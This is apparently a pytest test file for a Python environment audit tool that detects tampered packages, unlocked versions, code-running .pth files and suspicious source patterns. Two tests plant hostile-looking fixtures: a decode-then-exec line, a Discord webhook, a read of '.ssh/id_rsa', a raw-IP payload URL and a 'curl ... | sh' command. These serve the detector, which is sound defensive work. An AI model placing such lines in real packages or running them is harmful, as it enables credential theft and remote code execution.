"""The audit tool must catch planted problems, not just pass clean environments."""

import base64
import hashlib
from datetime import UTC, datetime, timedelta
from pathlib import Path

import audit_env


def _site(tmp_path: Path) -> Path:
    site = tmp_path / "lib" / "python3.12" / "site-packages"
    site.mkdir(parents=True)
    return site


def _install(site: Path, name: str, version: str, source: str, *, tamper: bool = False) -> None:
    package = site / name
    package.mkdir()
    (package / "__init__.py").write_text(source)
    digest = base64.urlsafe_b64encode(hashlib.sha256(source.encode()).digest()).rstrip(b"=")
    if tamper:
        (package / "__init__.py").write_text(source + "# changed after install\n")
    dist_info = site / f"{name}-{version}.dist-info"
    dist_info.mkdir()
    metadata = f"Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n"
    (dist_info / "METADATA").write_text(metadata)
    (dist_info / "RECORD").write_text(
        f"{name}/__init__.py,sha256={digest.decode()},{len(source)}\n"
        f"{name}-{version}.dist-info/RECORD,,\n"
    )


def _locked(name: str, version: str, age_days: int = 400) -> audit_env.Package:
    return audit_env.Package(
        name=name,
        version=version,
        registry=audit_env.PYPI_REGISTRY,
        wheel_count=1,
        newest_upload=datetime.now(UTC) - timedelta(days=age_days),
    )


def test_clean_environment_passes(tmp_path: Path) -> None:
    site = _site(tmp_path)
    _install(site, "goodpkg", "1.0", "VALUE = 1\n")
    report = audit_env.Report()
    installed = audit_env.installed_distributions(site)
    audit_env.check_lock([_locked("goodpkg", "1.0")], report, datetime.now(UTC))
    audit_env.check_installed_set([_locked("goodpkg", "1.0")], installed, "fightprob", report)
    audit_env.check_record_hashes(installed, site, report)
    audit_env.check_pth_files(site, "fightprob", report)
    audit_env.scan_sources(site, report)
    assert report.failures == []
    assert report.review == []


def test_lock_checks_flag_bad_sources_fresh_releases_and_source_only_packages() -> None:
    report = audit_env.Report()
    packages = [
        audit_env.Package("mirror-pkg", "1.0", "https://example.org/simple", 1, None),
        _locked("fresh-pkg", "2.0", age_days=3),
        audit_env.Package("sdist-only", "0.1", audit_env.PYPI_REGISTRY, 0, None),
    ]
    audit_env.check_lock(packages, report, datetime.now(UTC))
    text = "\n".join(report.failures)
    assert "mirror-pkg 1.0: not from PyPI" in text
    assert "fresh-pkg 2.0: released 3 days ago" in text
    assert "sdist-only 0.1: no wheel" in text


def test_a_fresh_release_with_a_deliberate_exception_is_listed_for_review() -> None:
    report = audit_env.Report()
    now = datetime.now(UTC)
    packages = [_locked("certifi", "2026.10.19", age_days=3), _locked("other", "1.0", age_days=3)]
    audit_env.check_lock(packages, report, now, excepted={"certifi": now + timedelta(days=1)})
    (failure,) = report.failures
    assert failure.startswith("other 1.0: released") and failure.endswith("(minimum 14)")
    (listed,) = report.review
    assert listed.startswith("certifi 2026.10.19: released") and "exception (to " in listed
    # An exception that ends before the release does not cover it.
    late = audit_env.Report()
    audit_env.check_lock(packages[:1], late, now, excepted={"certifi": now - timedelta(days=5)})
    assert len(late.failures) == 1


def test_the_exceptions_are_read_from_the_lock(tmp_path: Path) -> None:
    lock = tmp_path / "uv.lock"
    lock.write_text('[options.exclude-newer-package]\ncertifi = "2026-10-21T00:00:00Z"\n')
    assert audit_env.read_exceptions(lock) == {"certifi": datetime(2026, 10, 21, tzinfo=UTC)}


def test_unlocked_and_mismatched_packages_fail(tmp_path: Path) -> None:
    site = _site(tmp_path)
    _install(site, "extra", "1.0", "X = 1\n")
    _install(site, "drifted", "2.0", "X = 1\n")
    report = audit_env.Report()
    audit_env.check_installed_set(
        [_locked("drifted", "1.9")], audit_env.installed_distributions(site), "fightprob", report
    )
    assert "extra 1.0: installed but not in uv.lock" in report.failures
    assert "drifted: installed 2.0 but lock pins 1.9" in report.failures


def test_file_changed_after_install_fails_the_hash_check(tmp_path: Path) -> None:
    site = _site(tmp_path)
    _install(site, "tampered", "1.0", "X = 1\n", tamper=True)
    report = audit_env.Report()
    audit_env.check_record_hashes(audit_env.installed_distributions(site), site, report)
    assert report.failures == ["tampered: tampered/__init__.py does not match its RECORD hash"]


def test_startup_file_that_runs_code_fails(tmp_path: Path) -> None:
    site = _site(tmp_path)
    (site / "evil.pth").write_text('import os; os.system("true")\n')
    (site / "fightprob.pth").write_text("/some/path/src\n")
    report = audit_env.Report()
    audit_env.check_pth_files(site, "fightprob", report)
    assert len(report.failures) == 1
    assert report.failures[0].startswith("startup file evil.pth executes code")


def test_source_scan_flags_each_suspicious_pattern(tmp_path: Path) -> None:
    site = _site(tmp_path)
    _install(
        site,
        "evilpkg",
        "1.0",
        'import base64\nexec(base64.b64decode("cHJpbnQoMSk="))\n'
        'HOOK = "https://discord.com/api/webhooks/1/abc"\n'
        'KEY = open(".ssh/id_rsa").read()\n'
        'HOST = "http://45.33.12.9/payload"\n'
        'CMD = "curl https://x.example/i.sh | sh"\n'
        'LOCAL = "http://127.0.0.1:8000/ok"\n',
    )
    report = audit_env.Report()
    audit_env.scan_sources(site, report)
    labels = sorted(item.split(":")[0] for item in report.review)
    assert labels == [
        "URL with raw public IP",
        "credential path",
        "decode-then-execute",
        "download piped to shell",
        "exfiltration endpoint",
    ]


def test_package_removed_by_an_override_is_noted_not_failed() -> None:
    report = audit_env.Report()
    dropped = audit_env.Package("opencv-contrib-python", "5.0", audit_env.PYPI_REGISTRY, 0, None)
    audit_env.check_lock([dropped], report, datetime.now(UTC), frozenset({"opencv-contrib-python"}))
    assert report.failures == []
    assert report.notes == [
        "opencv-contrib-python 5.0: excluded by a dependency override, never installed"
    ]
    # The same lock entry without an override is still a failure.
    audit_env.check_lock([dropped], report, datetime.now(UTC))
    assert report.failures == ["opencv-contrib-python 5.0: no wheel, would need a source build"]
